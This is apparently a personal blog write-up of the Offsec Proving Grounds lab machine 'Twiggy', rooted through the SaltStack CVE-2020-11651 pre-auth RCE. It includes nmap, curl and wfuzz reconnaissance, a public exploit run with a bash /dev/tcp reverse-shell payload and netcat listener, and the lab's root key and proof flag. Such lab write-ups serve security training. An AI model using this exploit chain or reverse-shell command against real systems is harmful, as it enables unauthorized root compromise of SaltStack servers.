---
layout: post
title: "Offsec Proving Grounds - Twiggy Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-11-21
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux]
img: ":2025-11-21-twiggy/Pasted-image-20251121110052.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Twiggy — Proving Grounds

**IP:** 192.168.149.62  
**OS:** Linux  
**Stack:** SaltStack 3000, salt-api, ZeroMQ  
**Vulnerability chain:** CVE-2020-11651 pre-auth SaltStack RCE → root

---

## Overview

Twiggy is a SaltStack box that goes from nothing to root in a single exploit. The ZeroMQ ports are the tell — once you see 4505 and 4506 alongside a salt-api response header, CVE-2020-11651 is the obvious next move. The vulnerability bypasses authentication entirely over the message bus and delivers a root shell without any intermediate steps. The main friction is getting the salt Python package working with your local Python version, which requires a small patch before the exploit runs cleanly.

---

## Reconnaissance

### 2.1 Port Scan

```bash
export ip=192.168.149.62
nmap -Pn -p- -sV -sC -A $ip
```

**Open ports:**

| Port | Service | Version |
|------|---------|---------|
| 22/tcp | SSH | OpenSSH |
| 53/tcp | DNS | — |
| 80/tcp | HTTP | — |
| 4505/tcp | ZeroMQ ZMTP 2.0 | SaltStack publish bus |
| 4506/tcp | ZeroMQ ZMTP 2.0 | SaltStack return bus |
| 8000/tcp | HTTP | salt-api |

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh
53/tcp   open  domain
80/tcp   open  http
4505/tcp open  zmtp    ZeroMQ ZMTP 2.0
4506/tcp open  zmtp    ZeroMQ ZMTP 2.0
8000/tcp open  http
```

![:img](:2025-11-21-twiggy/Pasted-image-20251121110052.png)

### 2.2 Service / Web Enumeration

**Port 8000 — salt-api:**

I probed port 8000 with curl to identify the service:

```bash
curl http://192.168.149.62:8000 -v
```

The response revealed a critical header:

```
X-Upstream: salt-api/3000-1
```

```json
{"clients": ["local", "local_async", "local_batch", "local_subset", "runner", "runner_async", "ssh", "wheel", "wheel_async"], "return": "Welcome"}
```

![:img](:2025-11-21-twiggy/Pasted-image-20251121112434.png)

The `salt-api/3000-1` header fingerprinted the service as SaltStack 3000. Combined with ports 4505 and 4506 (ZeroMQ — SaltStack's default message bus), this identified a SaltStack master.

**Port 80:**

Port 80 returned an admin page. Directory brute-force confirmed no additional paths of interest.

```bash
wfuzz -c -z file,/usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt --hc 404,301 "http://192.168.149.62/FUZZ"
```

![:img](:2025-11-21-twiggy/Pasted-image-20251121114107.png)

![:img](:2025-11-21-twiggy/Pasted-image-20251121112340.png)

![:img](:2025-11-21-twiggy/Pasted-image-20251121114934.png)

---

## Vulnerability Identification

**CVE-2020-11651 — SaltStack 3000 Pre-Authentication Remote Code Execution**

SaltStack's master process exposes administrative functions over the ZeroMQ message bus on port 4506. The `ClearFuncs` class handles unauthenticated requests and improperly exposes methods that should require authentication — including `_prep_auth_info()`, which returns the master's root key. With the root key, an attacker can call any Salt runner function, including `cmd.exec_code`, achieving arbitrary command execution as root without any credentials.

EDB 48421 / GitHub PoC: <https://github.com/dozernz/cve-2020-11651>

---

## Exploitation

### Step 1: CVE-2020-11651 — SaltStack Pre-Auth RCE

I located the exploit via searchsploit and confirmed the GitHub PoC:

```bash
searchsploit saltstack
searchsploit -m 48421
```

![:img](:2025-11-21-twiggy/Pasted-image-20251122010558.png)

The exploit requires the `salt` Python package, which has a compatibility issue with Python 3.8. I set up a virtual environment and patched the package:

```bash
python3 -m venv env
. ./env/bin/activate
pip install distro salt
sed -i 's/from platform import _supported_dists//' ./env/lib/python3.8/site-packages/salt/grains/core.py
sed -i 's/_supported_dists +=/_supported_dists =/' ./env/lib/python3.8/site-packages/salt/grains/core.py
```

I started a netcat listener and launched the exploit:

```bash
nc -lvp 4505
```

```bash
python3 exploit.py 192.168.149.62 master 'bash -i >& /dev/tcp/<LHOST>/4505 0>&1'
```

![:img](:2025-11-21-twiggy/Pasted-image-20251121121038.png)

The exploit authenticated to the SaltStack master, retrieved the root key, and delivered the reverse shell:

```
Retrieved root key: 8tnPuz4Fk+nH4c2CVW3/1BBbWofubqMZGJ1gkEkiB6WzlnyqQ7muDw3dbtKNwTMjUU6IcNFD9VY=
Got response for attempting master shell: {'jid': '20200518074808085260', 'tag': 'salt/run/20200518074808085260'}. Looks promising!
```

![:img](:2025-11-21-twiggy/Pasted-image-20251122011353.png)

![:img](:2025-11-21-twiggy/Pasted-image-20251122011407.png)

![:img](:2025-11-21-twiggy/Pasted-image-20251122011427.png)

The shell landed directly as **root** — no privilege escalation required.

```
[root@localhost root]# id
uid=0(root) gid=0(root) groups=0(root)
```

---

## Proof

**local.txt:** N/A — shell landed directly as root via CVE-2020-11651; no intermediate user shell was obtained.

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
twiggy
root
f930d3d698e4b52fbe7049f6d2f0fca3

inet 192.168.149.62/24
```

![:img](:2025-11-21-twiggy/Pasted-image-20251122011553.png)

---

## What I Learned

**What worked:** Fingerprinting the service from the response header before doing anything else. `X-Upstream: salt-api/3000-1` in the curl response was the only identification needed — from there, the CVE was unambiguous.

**What I got stuck on:** The `salt` Python package has a compatibility issue with Python 3.8 that causes an import error on startup. The fix is a two-line sed patch to `core.py` — but without knowing this in advance, the error message points at the wrong thing and looks like a dependency issue.

**Key takeaway:** ZeroMQ ports 4505 and 4506 are a dead giveaway for SaltStack. When you see them alongside a salt-api response on 8000, go straight to CVE-2020-11651 — there's no reason to enumerate further. The protocol identification tells you everything you need.

---

## References

- <https://www.exploit-db.com/exploits/48421> — SaltStack 3000 Pre-Auth RCE
- <https://github.com/dozernz/cve-2020-11651> — CVE-2020-11651 PoC
- <https://nvd.nist.gov/vuln/detail/CVE-2020-11651>
- CWE-862: Missing Authorization
